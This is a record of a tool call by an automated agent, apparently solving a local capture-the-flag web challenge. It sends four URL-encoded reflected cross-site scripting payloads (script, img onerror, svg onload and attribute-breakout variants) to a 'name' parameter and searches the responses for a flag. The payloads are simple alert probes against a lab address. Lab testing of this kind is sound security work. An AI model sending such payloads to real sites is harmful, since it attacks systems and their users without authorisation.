# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, fallback to do_http_request if batch fails","directly_call_identifier":"xss_payload_response_check","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32808","concurrent":4,"delay-seconds":0,"https":"auto","keyword":"flag","max-body-size":4096,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_[current-nonce]|\u003e\n/page?name=%22%3E%3Cscript%3Ealert('XSS')%3C/script%3E\n/page?name=%22%3E%3Cimg%20src=x%20onerror=alert('XSS')%3E\n/page?name=%3Csvg/onload=alert('XSS')%3E\n/page?name=%22%20onfocus=alert('XSS')%20autofocus=%22\n\u003c|TOOL_PARAM_paths_END_[current-nonce]|\u003e","redirect-times":3,"timeout":10},"next_movements":[{"content":"通过HTTP响应验证XSS Payload回显与flag提取","id":"basic_reflected_xss_test","op":"doing"}]}
```

